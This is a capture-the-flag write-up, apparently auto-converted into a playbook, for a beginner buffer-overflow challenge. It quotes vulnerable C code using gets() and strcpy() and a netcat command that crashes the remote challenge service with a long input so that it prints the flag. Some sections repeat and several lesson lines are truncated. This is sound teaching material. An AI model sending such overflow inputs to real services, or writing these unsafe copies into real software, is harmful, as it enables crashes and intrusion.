# Buffer Overflow 0

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F6CBD980F876D072`
> Repository: patorsiang/ctf-writeups
> Original path: practice/cylabacademy/challenges/beginners-guide-to-the-challenge-library/buffer-overflow-0/README.md
> Source: https://github.com/patorsiang/ctf-writeups/blob/035b7b41773f74bca12eb1cda7b3facfa567966b/practice/cylabacademy/challenges/beginners-guide-to-the-challenge-library/buffer-overflow-0/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CyLab Academy / picoCTF
**Difficulty:** 

## Description

The challenge gives a vulnerable C program and a remote service: The goal is to overflow the correct buffer. In this program, causing a segmentation fault is enough because the signal handler prints the flag.

## Concept

The challenge gives a vulnerable C program and a remote service: The goal is to overflow the correct buffer. In this program, causing a segmentation fault is enough because the signal handler prints the flag.

## Objective

Reproduce the documented solution for Buffer Overflow 0 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Problem Summary
- First Observations
- First Observations (command 2)
- Key Idea

## Tools

netcat, python, file

## Phases

### analysis: Problem Summary

The challenge gives a vulnerable C program and a remote service: The goal is to overflow the correct buffer. In this program, causing a segmentation fault is enough because the signal handler prints the flag.

```bash
nc saturn.picoctf.net 49871
```

### analysis: First Observations

The binary is a 32-bit Linux executable: On macOS, the binary is useful for inspection but not directly runnable without a Linux environment. The source is enough to solve the challenge. The program reads flag.txt, registers a segmentation-fault handler, then asks for input: The handler prints the flag:

```c
signal(SIGSEGV, sigsegv_handler);
printf("Input: ");
char buf1[100];
gets(buf1);
vuln(buf1);
```

**Expected:** ELF 32-bit LSB pie executable, Intel 80386

### analysis: First Observations (command 2)

The binary is a 32-bit Linux executable: On macOS, the binary is useful for inspection but not directly runnable without a Linux environment. The source is enough to solve the challenge. The program reads flag.txt, registers a segmentation-fault handler, then asks for input: The handler prints the flag:

```c
void sigsegv_handler(int sig) {
  printf("%s\n", flag);
  fflush(stdout);
  exit(1);
}
```

**Expected:** ELF 32-bit LSB pie executable, Intel 80386

### analysis: Key Idea

This challenge wants a crash. Usually a segmentation fault means the exploit failed. Here, the program has a custom SIGSEGV handler that prints the flag. So the goal is simply to provide enough input to overflow the smaller buffer and crash the program. The dangerous copy happens in vuln(): buf2 has room for only 16 bytes, but strcpy() keeps copying until it reaches a null byte. A long input overwrites past buf2, corrupts the stack, and eventually triggers SIGSEGV.

```c
void vuln(char *input){
  char buf2[16];
  strcpy(buf2, input);
}
```

### exploitation: Solution Walkthrough

1. Read vuln.c. 2. Notice gets(buf1) accepts unchecked user input. 3. Notice strcpy(buf2, input) copies that input into a 16-byte buffer. 4. Notice sigsegv_handler() prints flag. 5. Send a long string to the remote service. The exact payload does not need careful address control. A simple long line is enough: Output:

```bash
python3 -c "print('A'*100)" | nc saturn.picoctf.net 49871
```

**Expected:** Input: <REDACTED_FLAG>

### analysis: Commands Or Script

From the challenge directory:

```bash
file vuln vuln.c
sed -n '1,120p' vuln.c
python3 -c "print('A'*100)" | nc saturn.picoctf.net 49871
```

### flag_recovery: Flag

Perform the documented Flag step.

**Expected:** <REDACTED_FLAG>

## Lessons Learned

- gets() is unsafe because it does not know the destination buffer size.
- strcpy() is unsafe when the source length is not checked against the
- Not every binary exploitation challenge needs shellcode or return-address
- Read signal handlers. They can change what "crashing the program" means.

## Source

- Repository: `patorsiang/ctf-writeups`
- Path: `practice/cylabacademy/challenges/beginners-guide-to-the-challenge-library/buffer-overflow-0/README.md`
- Commit: `035b7b41773f74bca12eb1cda7b3facfa567966b`
- URL: https://github.com/patorsiang/ctf-writeups/blob/035b7b41773f74bca12eb1cda7b3facfa567966b/practice/cylabacademy/challenges/beginners-guide-to-the-challenge-library/buffer-overflow-0/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
